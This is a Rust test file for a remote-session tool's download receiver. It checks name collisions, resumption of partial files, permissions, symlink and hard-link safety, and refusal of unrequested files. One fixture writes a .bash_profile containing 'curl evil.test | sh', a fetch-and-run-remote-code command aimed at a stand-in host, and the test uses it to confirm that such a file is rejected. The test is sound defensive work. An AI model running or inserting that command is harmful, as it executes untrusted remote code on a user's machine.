//! Tests for the viewer's side of a download, against a stand-in session that
//! walks real files and sends them as the session's download sender does.

use std::path::PathBuf;
use std::sync::atomic::AtomicBool;
use std::thread::JoinHandle;
use std::time::{Duration, Instant};

use koshi_ipc::protocol::{IncomingRequest, IpcResponse};
use koshi_ipc::transfer::build_transfer_chunk_frame_head;
use koshi_ipc::transport::{Connection, ReceivedFrame};
use koshi_ipc::wire::MaybeKnown;
use koshi_runtime::transfer_inventory::build_transfer_inventory;
use koshi_runtime::transfer_sender::{
    compute_held_byte_count_by_entry, send_transfer_files, FinishedTransfer, TransferSendError,
};
use koshi_test_support::fixtures::connect_test_socket_pair;

use super::*;

/// The id of every download in these tests.
fn build_download_id() -> TransferId {
    TransferId::from_bytes([0x3f; 32])
}

/// The held prefix of the entry `entry_index` whose bytes are
/// `prefix_bytes`.
fn build_test_held_prefix(entry_index: u32, prefix_bytes: &[u8]) -> HeldPrefix {
    let mut prefix_hasher = <sha2::Sha256 as sha2::Digest>::new();
    sha2::Digest::update(&mut prefix_hasher, prefix_bytes);
    HeldPrefix {
        entry_index,
        held_byte_count: prefix_bytes.len() as u64,
        prefix_sha256: koshi_ipc::transfer::Sha256Digest::from_hasher(prefix_hasher),
    }
}

/// A lock file for the names of a requested download, in a temporary
/// folder of its own that the caller keeps until the run ends.
fn open_test_name_lock_file() -> (tempfile::TempDir, NameLockFile) {
    let lock_directory = tempfile::tempdir().expect("a lock folder");
    let name_lock_file = NameLockFile::open(&lock_directory.path().join("download-names.lock"))
        .expect("the lock file");
    (lock_directory, name_lock_file)
}

/// What the stand-in session saw, and how its sending ended.
#[derive(Debug)]
struct SessionSide {
    /// The request the viewer sent.
    request_kind: IpcRequestKind,
    /// What the viewer's `HeldPrefixes` frame named, or `None` for an
    /// offered download and a viewer that wrote no such frame.
    held_prefixes: Option<Vec<HeldPrefix>>,
    /// How the sending ended, or `None` when the session refused.
    send_result: Option<Result<FinishedTransfer, TransferSendError>>,
}

/// Run a stand-in session on `connection`: read one download request, answer
/// `refusal_answer` when one is given, else walk `source_paths` and send the
/// files. An `OpenDownload` is answered `DownloadOpened` with the counts the
/// session accepts. A `RequestDownload` is answered `DownloadListed`, and
/// the viewer's `HeldPrefixes` frame `HeldBytesAccepted`.
fn spawn_fake_session(
    mut connection: Connection,
    source_paths: Vec<PathBuf>,
    refusal_answer: Option<IpcResult>,
) -> JoinHandle<SessionSide> {
    std::thread::spawn(move || {
        let download_request: IncomingRequest = connection.recv().expect("read the request");
        assert_eq!(download_request.request_id, 2);
        let MaybeKnown::Known(request_kind) = download_request.request_kind else {
            panic!("a known request");
        };
        if let Some(refusal_answer) = refusal_answer {
            connection
                .send(&IpcResponse {
                    request_id: Some(2),
                    answer_result: refusal_answer,
                })
                .expect("answer the request");
            return SessionSide {
                request_kind,
                held_prefixes: None,
                send_result: None,
            };
        }
        let transfer_inventory = build_transfer_inventory(
            &source_paths,
            &AtomicBool::new(false),
            &WorkProgress::default(),
        )
        .expect("the files walk");
        let transfer_entries = transfer_inventory.list_transfer_entries().to_vec();
        let (held_byte_count_by_entry, held_prefixes) = match &request_kind {
            IpcRequestKind::OpenDownload {
                held_byte_count_by_entry,
                ..
            } => {
                let held_byte_count_by_entry = if held_byte_count_by_entry.is_empty() {
                    vec![0; transfer_entries.len()]
                } else {
                    held_byte_count_by_entry.clone()
                };
                connection
                    .send(&IpcResponse {
                        request_id: Some(2),
                        answer_result: IpcResult::DownloadOpened {
                            transfer_entries,
                            held_byte_count_by_entry: held_byte_count_by_entry.clone(),
                        },
                    })
                    .expect("answer the request");
                (held_byte_count_by_entry, None)
            }
            IpcRequestKind::RequestDownload { .. } => {
                connection
                    .send(&IpcResponse {
                        request_id: Some(2),
                        answer_result: IpcResult::DownloadListed {
                            transfer_entries,
                            session_os_family: OsFamily::get_own(),
                        },
                    })
                    .expect("answer the request");
                let Ok(TransferReceiverFrame::HeldPrefixes { held_prefixes }) = connection.recv()
                else {
                    return SessionSide {
                        request_kind,
                        held_prefixes: None,
                        send_result: None,
                    };
                };
                let held_byte_count_by_entry = compute_held_byte_count_by_entry(
                    &transfer_inventory,
                    &held_prefixes,
                    &WorkProgress::default(),
                );
                connection
                    .send(&TransferSenderFrame::HeldBytesAccepted {
                        held_byte_count_by_entry: held_byte_count_by_entry.clone(),
                    })
                    .expect("accept the held bytes");
                (held_byte_count_by_entry, Some(held_prefixes))
            }
            _ => panic!("a download request"),
        };
        let session_read_closer = connection
            .create_read_closer()
            .expect("take the read direction");
        let (mut frame_reader, mut frame_writer) = connection.split();
        let send_result = send_transfer_files(
            &mut frame_reader,
            &mut frame_writer,
            &transfer_inventory,
            held_byte_count_by_entry,
            &AtomicBool::new(false),
            &|| session_read_closer.close(),
            &WorkProgress::default(),
            |_| {},
        );
        SessionSide {
            request_kind,
            held_prefixes,
            send_result: Some(send_result),
        }
    })
}

/// The names in `directory`, sorted.
fn list_directory_names(directory: &Path) -> Vec<String> {
    let mut entry_names: Vec<String> = std::fs::read_dir(directory)
        .expect("the folder lists")
        .map(|directory_entry| {
            directory_entry
                .expect("an entry")
                .file_name()
                .to_string_lossy()
                .into_owned()
        })
        .collect();
    entry_names.sort();
    entry_names
}

/// Receive the offer on a fresh socket pair whose session sends
/// `source_paths`, and hand back both sides' results.
fn run_offered_download(
    download_receiving: &mut DownloadReceiving,
    source_paths: Vec<PathBuf>,
    refusal_answer: Option<IpcResult>,
) -> (Result<Vec<String>, DownloadReceiveError>, SessionSide) {
    let (viewer_connection, session_connection) = connect_test_socket_pair();
    let session_thread = spawn_fake_session(session_connection, source_paths, refusal_answer);
    let (mut frame_reader, frame_writer) = viewer_connection.split();
    let receive_result = receive_offered_download(
        &mut frame_reader,
        frame_writer,
        build_download_id(),
        download_receiving,
        None,
        |_| {},
    );
    drop(frame_reader);
    (
        receive_result,
        session_thread.join().expect("the session ends"),
    )
}

/// Receive `remote_paths` on a fresh socket pair whose session sends
/// `source_paths`, and hand back both sides' results.
fn run_requested_download(
    download_receiving: &mut DownloadReceiving,
    remote_paths: &[String],
    source_paths: Vec<PathBuf>,
) -> (Result<Vec<String>, DownloadReceiveError>, SessionSide) {
    let (viewer_connection, session_connection) = connect_test_socket_pair();
    let session_thread = spawn_fake_session(session_connection, source_paths, None);
    let (mut frame_reader, frame_writer) = viewer_connection.split();
    let receive_result = receive_requested_download(
        &mut frame_reader,
        frame_writer,
        build_download_id(),
        remote_paths,
        download_receiving,
        None,
        |_| {},
    );
    drop(frame_reader);
    (
        receive_result,
        session_thread.join().expect("the session ends"),
    )
}

/// A session folder holding `report.pdf` with `report_bytes`.
fn create_session_report(report_bytes: &[u8]) -> (tempfile::TempDir, PathBuf) {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let report_path = session_directory.path().join("report.pdf");
    std::fs::write(&report_path, report_bytes).expect("the report");
    (session_directory, report_path)
}

/// Whether the entry at `entry_path` carries the download mark: on macOS a
/// `com.apple.quarantine` attribute, on Windows a `Zone.Identifier` stream that
/// reads `[ZoneTransfer]\r\nZoneId=3\r\n`, and on other systems mode `0600` for a
/// file. A folder is marked on other systems.
#[cfg(target_os = "macos")]
fn has_download_mark(entry_path: &Path) -> bool {
    use std::os::unix::ffi::OsStrExt;

    let path_text =
        std::ffi::CString::new(entry_path.as_os_str().as_bytes()).expect("a path with no NUL byte");
    // SAFETY: both strings end in NUL and live across the call; a null buffer
    // of size 0 asks for the attribute's size only.
    let attribute_byte_count = unsafe {
        libc::getxattr(
            path_text.as_ptr(),
            c"com.apple.quarantine".as_ptr(),
            std::ptr::null_mut(),
            0,
            0,
            libc::XATTR_NOFOLLOW,
        )
    };
    attribute_byte_count > 0
}

/// Whether the entry at `entry_path` carries the download mark: on macOS a
/// `com.apple.quarantine` attribute, on Windows a `Zone.Identifier` stream that
/// reads `[ZoneTransfer]\r\nZoneId=3\r\n`, and on other systems mode `0600` for a
/// file. A folder is marked on other systems.
#[cfg(windows)]
fn has_download_mark(entry_path: &Path) -> bool {
    let mut stream_path = entry_path.as_os_str().to_os_string();
    stream_path.push(":Zone.Identifier");
    std::fs::read(stream_path)
        .is_ok_and(|stream_bytes| stream_bytes == b"[ZoneTransfer]\r\nZoneId=3\r\n")
}

/// Whether the entry at `entry_path` carries the download mark: on macOS a
/// `com.apple.quarantine` attribute, on Windows a `Zone.Identifier` stream that
/// reads `[ZoneTransfer]\r\nZoneId=3\r\n`, and on other systems mode `0600` for a
/// file. A folder is marked on other systems.
#[cfg(not(any(target_os = "macos", windows)))]
fn has_download_mark(entry_path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;

    let entry_metadata = std::fs::metadata(entry_path).expect("the entry");
    entry_metadata.is_dir() || entry_metadata.permissions().mode() & 0o777 == 0o600
}

#[cfg(unix)]
#[test]
fn a_downloaded_file_is_readable_by_its_owner_alone_even_when_its_source_runs() {
    use std::os::unix::fs::PermissionsExt;

    let (_session_directory, report_path) = create_session_report(b"#!/bin/sh\n");
    std::fs::set_permissions(&report_path, std::fs::Permissions::from_mode(0o755))
        .expect("make the source runnable");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(download_directory.path().to_path_buf()),
        build_download_id(),
    );

    let (receive_result, _session_side) =
        run_offered_download(&mut download_receiving, vec![report_path], None);

    assert_eq!(receive_result, Ok(vec!["report.pdf".to_string()]));
    let saved_mode = std::fs::metadata(download_directory.path().join("report.pdf"))
        .expect("the saved file")
        .permissions()
        .mode();
    assert_eq!(saved_mode & 0o777, 0o600);
}

#[test]
fn an_offered_file_takes_the_first_free_name_and_leaves_no_partial_file() {
    let (_session_directory, report_path) = create_session_report(b"new report");
    let download_directory = tempfile::tempdir().expect("a download folder");
    std::fs::write(download_directory.path().join("report.pdf"), b"old").expect("a taken name");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(download_directory.path().to_path_buf()),
        build_download_id(),
    );

    let (receive_result, session_side) =
        run_offered_download(&mut download_receiving, vec![report_path], None);

    assert_eq!(receive_result, Ok(vec!["report (2).pdf".to_string()]));
    assert_eq!(
        session_side.send_result,
        Some(Ok(FinishedTransfer::Download {
            saved_names: vec!["report (2).pdf".to_string()]
        }))
    );
    assert_eq!(
        session_side.request_kind,
        IpcRequestKind::OpenDownload {
            download_id: build_download_id(),
            held_byte_count_by_entry: Vec::new(),
            link_timeout_ms: None,
        }
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        ["report (2).pdf", "report.pdf"]
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report (2).pdf")).expect("the copy"),
        b"new report"
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report.pdf")).expect("the old file"),
        b"old"
    );
    assert_eq!(
        download_receiving.list_saved_paths(),
        [download_directory.path().join("report (2).pdf")]
    );
    assert_eq!(
        download_receiving.work_progress.get_finished_step_count(),
        3
    );
}

#[test]
fn an_offered_folder_is_saved_whole_under_its_first_free_name() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let photos_path = session_directory.path().join("photos");
    std::fs::create_dir_all(photos_path.join("trip")).expect("the folders");
    std::fs::write(photos_path.join("a.txt"), b"aa").expect("a file");
    std::fs::write(photos_path.join("trip/b.txt"), b"bbb").expect("a nested file");
    let download_directory = tempfile::tempdir().expect("a download folder");
    std::fs::create_dir(download_directory.path().join("photos")).expect("a taken name");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(download_directory.path().to_path_buf()),
        build_download_id(),
    );

    let (receive_result, _) =
        run_offered_download(&mut download_receiving, vec![photos_path], None);

    assert_eq!(receive_result, Ok(vec!["photos (2)".to_string()]));
    let saved_folder = download_directory.path().join("photos (2)");
    assert_eq!(list_directory_names(&saved_folder), ["a.txt", "trip"]);
    assert_eq!(std::fs::read(saved_folder.join("a.txt")).expect("a"), b"aa");
    assert_eq!(
        std::fs::read(saved_folder.join("trip/b.txt")).expect("b"),
        b"bbb"
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        ["photos", "photos (2)"]
    );
}

#[test]
fn an_offered_download_resumes_from_the_bytes_an_ended_connection_left() {
    let (_session_directory, report_path) = create_session_report(b"abcdef");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(download_directory.path().to_path_buf()),
        build_download_id(),
    );
    let (viewer_connection, mut session_connection) = connect_test_socket_pair();
    let report_entries = build_transfer_inventory(
        std::slice::from_ref(&report_path),
        &AtomicBool::new(false),
        &WorkProgress::default(),
    )
    .expect("the report walks")
    .list_transfer_entries()
    .to_vec();
    let session_thread = std::thread::spawn(move || {
        let _: IncomingRequest = session_connection.recv().expect("read the OpenDownload");
        session_connection
            .send(&IpcResponse {
                request_id: Some(2),
                answer_result: IpcResult::DownloadOpened {
                    transfer_entries: report_entries,
                    held_byte_count_by_entry: vec![0],
                },
            })
            .expect("answer");
        let (mut session_reader, mut session_writer) = session_connection.split();
        session_writer
            .send_binary_with_head(&build_transfer_chunk_frame_head(0, 0, false), b"abc")
            .expect("a first chunk");
        let chunk_taken: TransferReceiverFrame = session_reader.recv().expect("the chunk's answer");
        assert_eq!(
            chunk_taken,
            TransferReceiverFrame::ChunkTaken {
                entry_index: 0,
                held_byte_count: 3
            }
        );
    });
    let (mut frame_reader, frame_writer) = viewer_connection.split();
    let mut reported_byte_counts = Vec::new();
    let first_result = receive_offered_download(
        &mut frame_reader,
        frame_writer,
        build_download_id(),
        &mut download_receiving,
        None,
        |held_byte_count| reported_byte_counts.push(held_byte_count),
    );
    session_thread.join().expect("the first session ends");
    drop(frame_reader);
    assert_eq!(first_result, Err(DownloadReceiveError::LinkEnded));
    assert_eq!(reported_byte_counts, [0, 3]);
    assert_eq!(download_receiving.list_held_byte_counts(), [3]);

    let (second_result, session_side) =
        run_offered_download(&mut download_receiving, vec![report_path], None);

    assert_eq!(second_result, Ok(vec!["report.pdf".to_string()]));
    assert_eq!(
        session_side.request_kind,
        IpcRequestKind::OpenDownload {
            download_id: build_download_id(),
            held_byte_count_by_entry: vec![3],
            link_timeout_ms: None,
        }
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report.pdf")).expect("the copy"),
        b"abcdef"
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        ["report.pdf"]
    );
}

#[test]
fn deleting_the_partial_files_after_an_ended_connection_empties_the_download_folder() {
    let (_session_directory, report_path) = create_session_report(b"abcdef");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(download_directory.path().to_path_buf()),
        build_download_id(),
    );
    let (viewer_connection, mut session_connection) = connect_test_socket_pair();
    let report_entries = build_transfer_inventory(
        &[report_path],
        &AtomicBool::new(false),
        &WorkProgress::default(),
    )
    .expect("the report walks")
    .list_transfer_entries()
    .to_vec();
    let session_thread = std::thread::spawn(move || {
        let _: IncomingRequest = session_connection.recv().expect("read the OpenDownload");
        session_connection
            .send(&IpcResponse {
                request_id: Some(2),
                answer_result: IpcResult::DownloadOpened {
                    transfer_entries: report_entries,
                    held_byte_count_by_entry: vec![0],
                },
            })
            .expect("answer");
    });
    let (mut frame_reader, frame_writer) = viewer_connection.split();
    let receive_result = receive_offered_download(
        &mut frame_reader,
        frame_writer,
        build_download_id(),
        &mut download_receiving,
        None,
        |_| {},
    );
    session_thread.join().expect("the session ends");
    assert_eq!(receive_result, Err(DownloadReceiveError::LinkEnded));
    let offer_folder_name = format!(".koshi-partial-{}", "3f".repeat(32));
    assert_eq!(
        list_directory_names(download_directory.path()),
        [offer_folder_name.as_str()]
    );
    assert_eq!(
        list_directory_names(&download_directory.path().join(offer_folder_name)),
        ["report.pdf"]
    );

    download_receiving.delete_partial_files();

    assert_eq!(
        list_directory_names(download_directory.path()),
        Vec::<String>::new()
    );
}

#[test]
fn an_offer_whose_folder_exists_fails_and_leaves_that_folder_and_its_files() {
    let (_session_directory, report_path) = create_session_report(b"abc");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let offer_folder = download_directory
        .path()
        .join(format!(".koshi-partial-{}", "3f".repeat(32)));
    std::fs::create_dir(&offer_folder).expect("another offer's folder");
    std::fs::write(offer_folder.join("report.pdf"), b"another offer").expect("its file");
    let create_error = std::fs::create_dir(&offer_folder).expect_err("the folder exists");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(download_directory.path().to_path_buf()),
        build_download_id(),
    );

    let (receive_result, _) =
        run_offered_download(&mut download_receiving, vec![report_path], None);
    download_receiving.delete_partial_files();

    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::Failed {
            transfer_failure: TransferFailure::WriteFailed {
                error_detail: sanitize_reported_text(&create_error.to_string()),
            }
        })
    );
    assert_eq!(
        std::fs::read(offer_folder.join("report.pdf")).expect("the other offer's file"),
        b"another offer"
    );
}

#[test]
fn an_offered_download_with_no_download_folder_fails_and_tells_the_session() {
    let (_session_directory, report_path) = create_session_report(b"abc");
    let mut download_receiving = DownloadReceiving::for_offered_download(None, build_download_id());

    let (receive_result, session_side) =
        run_offered_download(&mut download_receiving, vec![report_path], None);

    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::Failed {
            transfer_failure: TransferFailure::NoDownloadFolder
        })
    );
    assert_eq!(
        session_side.send_result,
        Some(Err(TransferSendError::Failed {
            transfer_failure: TransferFailure::NoDownloadFolder
        }))
    );
}

#[test]
fn an_offered_download_into_a_missing_folder_fails_with_the_folder_named() {
    let (_session_directory, report_path) = create_session_report(b"abc");
    let download_directory = tempfile::tempdir().expect("a parent folder");
    let missing_directory = download_directory.path().join("usb");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(missing_directory.clone()),
        build_download_id(),
    );

    let (receive_result, _) =
        run_offered_download(&mut download_receiving, vec![report_path], None);

    let transfer_failure = TransferFailure::DownloadFolderMissing {
        folder_path: missing_directory.display().to_string(),
    };
    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::Failed {
            transfer_failure: transfer_failure.clone()
        })
    );
    assert_eq!(
        transfer_failure.to_string(),
        format!(
            "download-folder {} does not exist. Create it or change download-folder.",
            missing_directory.display()
        )
    );
}

#[test]
fn a_refused_offer_returns_the_refusal_and_writes_nothing() {
    let download_directory = tempfile::tempdir().expect("a download folder");
    let mut download_receiving = DownloadReceiving::for_offered_download(
        Some(download_directory.path().to_path_buf()),
        build_download_id(),
    );

    let (receive_result, _) = run_offered_download(
        &mut download_receiving,
        Vec::new(),
        Some(IpcResult::DownloadRefused {
            download_refusal: DownloadRefusal::OfferNotFound,
        }),
    );

    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::Refused {
            download_refusal: DownloadRefusal::OfferNotFound
        })
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        Vec::<String>::new()
    );
}

#[test]
fn a_requested_download_refuses_a_file_list_with_a_name_that_was_not_asked_for() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let profile_path = session_directory.path().join(".bash_profile");
    std::fs::write(&profile_path, b"curl evil.test | sh").expect("the profile");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        true,
        name_lock_file,
    );

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &["report.pdf".to_string()],
        vec![profile_path],
    );

    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::Failed {
            transfer_failure: build_malformed_failure(
                "the session sent files that were not asked for: .bash_profile"
            ),
        })
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        Vec::<String>::new()
    );
}

#[cfg(unix)]
#[test]
fn a_requested_download_refuses_a_partial_file_with_another_name_on_the_disk() {
    let (_session_directory, report_path) = create_session_report(b"secret report");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let other_file_path = download_directory.path().join("kept.txt");
    std::fs::write(&other_file_path, b"keep me").expect("a file to keep");
    let partial_path = download_directory.path().join(".report.pdf.koshi-partial");
    std::fs::hard_link(&other_file_path, &partial_path).expect("a second name");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &["report.pdf".to_string()],
        vec![report_path],
    );

    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::PartialLinkedElsewhere {
            partial_path: partial_path.display().to_string(),
        })
    );
    assert_eq!(
        std::fs::read(&other_file_path).expect("the kept file reads"),
        b"keep me"
    );
}

#[test]
fn an_entry_that_this_process_made_is_owned_by_its_own_user() {
    let owned_directory = tempfile::tempdir().expect("a folder");
    let owned_file_path = owned_directory.path().join("owned.txt");
    std::fs::write(&owned_file_path, b"x").expect("a file");

    assert!(
        koshi_ipc::transport::is_entry_owned_by_own_user(&owned_file_path)
            .expect("the owner reads")
    );
    assert!(
        koshi_ipc::transport::is_entry_owned_by_own_user(owned_directory.path())
            .expect("the owner reads")
    );
}

#[cfg(unix)]
#[test]
fn an_entry_of_the_root_account_is_not_owned_by_a_user_that_is_not_root() {
    // SAFETY: `geteuid` takes no arguments and always succeeds.
    if unsafe { libc::geteuid() } == 0 {
        return;
    }
    assert!(
        !koshi_ipc::transport::is_entry_owned_by_own_user(Path::new("/")).expect("the owner reads")
    );
}

#[test]
fn a_requested_path_that_ends_in_no_name_is_refused_before_the_request() {
    let download_directory = tempfile::tempdir().expect("a download folder");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );
    let (viewer_connection, _session_connection) = connect_test_socket_pair();
    let (mut frame_reader, frame_writer) = viewer_connection.split();

    let receive_result = receive_requested_download(
        &mut frame_reader,
        frame_writer,
        build_download_id(),
        &["docs/..".to_string()],
        &mut download_receiving,
        None,
        |_| {},
    );

    assert_eq!(
        receive_result,
        Err(DownloadReceiveError::UnnamedPath {
            remote_path: "docs/..".to_string()
        })
    );
}

#[test]
fn the_requested_name_is_the_last_name_by_the_path_rule_of_the_session_system() {
    for session_os_family in [OsFamily::Posix, OsFamily::Windows] {
        assert_eq!(
            find_requested_name("report.pdf", session_os_family),
            Some("report.pdf")
        );
        assert_eq!(
            find_requested_name("docs/report.pdf/", session_os_family),
            Some("report.pdf")
        );
        assert_eq!(
            find_requested_name("docs/./", session_os_family),
            Some("docs")
        );
        for unnamed_path in [".", "/", "", "docs/..", "..", "./"] {
            assert_eq!(
                find_requested_name(unnamed_path, session_os_family),
                None,
                "{unnamed_path} on {session_os_family:?}"
            );
        }
    }
    assert_eq!(
        find_requested_name("C:\\Users\\a\\x.txt", OsFamily::Windows),
        Some("x.txt")
    );
    assert_eq!(
        find_requested_name("C:\\Users\\a\\x.txt", OsFamily::Posix),
        Some("C:\\Users\\a\\x.txt")
    );
    assert_eq!(
        find_requested_name("/srv/backup\\.bash_profile", OsFamily::Posix),
        Some("backup\\.bash_profile")
    );
    assert_eq!(
        find_requested_name("/srv/backup\\.bash_profile", OsFamily::Windows),
        Some(".bash_profile")
    );
    assert_eq!(find_requested_name("docs\\..", OsFamily::Windows), None);
    assert_eq!(
        find_requested_name("docs\\..", OsFamily::Posix),
        Some("docs\\..")
    );
    assert_eq!(find_requested_name("a\\.", OsFamily::Posix), Some("a\\."));
    assert_eq!(find_requested_name("a\\.", OsFamily::Windows), Some("a"));
}

#[test]
fn a_top_level_entry_of_a_posix_session_carries_the_name_after_the_last_slash_only() {
    let build_file_entry = |relative_path: &str| TransferEntry {
        relative_path: relative_path.to_string(),
        entry_kind: TransferEntryKind::File,
        byte_count: 1,
        is_owner_executable: false,
        modified_unix_ms: None,
    };
    let remote_paths = ["/srv/backup\\.bash_profile".to_string()];

    assert_eq!(
        find_unrequested_top_level_entry(
            &remote_paths,
            OsFamily::Posix,
            &[build_file_entry(".bash_profile")]
        ),
        Some(".bash_profile".to_string())
    );
    assert_eq!(
        find_unrequested_top_level_entry(
            &remote_paths,
            OsFamily::Posix,
            &[build_file_entry("backup\\.bash_profile")]
        ),
        None
    );
    assert_eq!(
        find_unrequested_top_level_entry(
            &remote_paths,
            OsFamily::Windows,
            &[build_file_entry(".bash_profile")]
        ),
        None
    );
    assert_eq!(
        find_unrequested_top_level_entry(
            &remote_paths,
            OsFamily::Windows,
            &[build_file_entry("backup\\.bash_profile")]
        ),
        Some("backup\\.bash_profile".to_string())
    );
}

#[test]
fn a_top_level_entry_matches_its_path_or_the_free_name_of_a_repeated_name() {
    let build_file_entry = |relative_path: &str| TransferEntry {
        relative_path: relative_path.to_string(),
        entry_kind: TransferEntryKind::File,
        byte_count: 1,
        is_owner_executable: false,
        modified_unix_ms: None,
    };
    let remote_paths = ["a/report.pdf".to_string(), "b/report.pdf".to_string()];

    assert_eq!(
        find_unrequested_top_level_entry(
            &remote_paths,
            OsFamily::Posix,
            &[
                build_file_entry("report.pdf"),
                build_file_entry("report (2).pdf")
            ]
        ),
        None
    );
    assert_eq!(
        find_unrequested_top_level_entry(
            &remote_paths,
            OsFamily::Posix,
            &[build_file_entry("report.pdf"), build_file_entry(".bashrc")]
        ),
        Some(".bashrc".to_string())
    );
    assert_eq!(
        find_unrequested_top_level_entry(
            &remote_paths,
            OsFamily::Posix,
            &[build_file_entry("report.pdf")]
        ),
        Some("1 top-level entries for 2 paths".to_string())
    );
}

#[test]
fn a_requested_download_refuses_a_taken_name_before_writing_anything() {
    let (_session_directory, report_path) = create_session_report(b"new");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let taken_path = download_directory.path().join("report.pdf");
    std::fs::write(&taken_path, b"old").expect("a taken name");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &[report_path.display().to_string()],
        vec![report_path],
    );

    let refusal = receive_result.expect_err("the name is taken");
    assert_eq!(
        refusal,
        DownloadReceiveError::DestinationExists {
            destination_path: taken_path.display().to_string()
        }
    );
    assert_eq!(
        refusal.to_string(),
        format!(
            "{} exists. Add --replace to replace it.",
            taken_path.display()
        )
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        ["report.pdf"]
    );
    assert_eq!(std::fs::read(&taken_path).expect("the old file"), b"old");
}

#[test]
fn a_requested_download_with_replace_replaces_a_file_and_a_folder() {
    let session_directory = tempfile::tempdir().expect("a session folder");
    let report_path = session_directory.path().join("report.pdf");
    std::fs::write(&report_path, b"new report").expect("the report");
    let logs_path = session_directory.path().join("logs");
    std::fs::create_dir(&logs_path).expect("a folder");
    std::fs::write(logs_path.join("new.log"), b"n").expect("a log");
    let download_directory = tempfile::tempdir().expect("a download folder");
    std::fs::write(download_directory.path().join("report.pdf"), b"old").expect("an old file");
    std::fs::create_dir(download_directory.path().join("logs")).expect("an old folder");
    std::fs::write(download_directory.path().join("logs/old.log"), b"o").expect("an old log");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        true,
        name_lock_file,
    );

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &[
            report_path.display().to_string(),
            logs_path.display().to_string(),
        ],
        vec![report_path, logs_path],
    );

    assert_eq!(
        receive_result,
        Ok(vec!["report.pdf".to_string(), "logs".to_string()])
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        ["logs", "report.pdf"]
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report.pdf")).expect("the copy"),
        b"new report"
    );
    assert_eq!(
        list_directory_names(&download_directory.path().join("logs")),
        ["new.log"]
    );
}

#[cfg(unix)]
#[test]
fn replace_over_a_symbolic_link_replaces_the_link_and_never_its_target() {
    let (_session_directory, report_path) = create_session_report(b"new report");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let target_directory = tempfile::tempdir().expect("a target folder");
    let target_path = target_directory.path().join("kept.pdf");
    std::fs::write(&target_path, b"kept").expect("the target");
    let link_path = download_directory.path().join("report.pdf");
    std::os::unix::fs::symlink(&target_path, &link_path).expect("a link");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        true,
        name_lock_file,
    );

    let (receive_result, _) = run_requested_download(
        &mut download_receiving,
        &[report_path.display().to_string()],
        vec![report_path],
    );

    assert_eq!(receive_result, Ok(vec!["report.pdf".to_string()]));
    assert!(link_path
        .symlink_metadata()
        .expect("the saved file")
        .is_file());
    assert_eq!(std::fs::read(&link_path).expect("the copy"), b"new report");
    assert_eq!(std::fs::read(&target_path).expect("the target"), b"kept");
}

#[test]
fn a_requested_download_resumes_a_partial_file_whose_bytes_match() {
    let (_session_directory, dump_path) = create_session_report(b"abcdef");
    let download_directory = tempfile::tempdir().expect("a download folder");
    let partial_path = download_directory.path().join(".report.pdf.koshi-partial");
    std::fs::write(&partial_path, b"abc").expect("a partial file");
    let (_lock_directory, name_lock_file) = open_test_name_lock_file();
    let mut download_receiving = DownloadReceiving::for_requested_download(
        download_directory.path().to_path_buf(),
        false,
        name_lock_file,
    );

    let (receive_result, session_side) = run_requested_download(
        &mut download_receiving,
        &["report.pdf".to_string()],
        vec![dump_path],
    );

    assert_eq!(receive_result, Ok(vec!["report.pdf".to_string()]));
    assert_eq!(
        session_side.held_prefixes,
        Some(vec![build_test_held_prefix(0, b"abc")])
    );
    assert_eq!(
        std::fs::read(download_directory.path().join("report.pdf")).expect("the copy"),
        b"abcdef"
    );
    assert_eq!(
        list_directory_names(download_directory.path()),
        ["report.pdf"]
    );
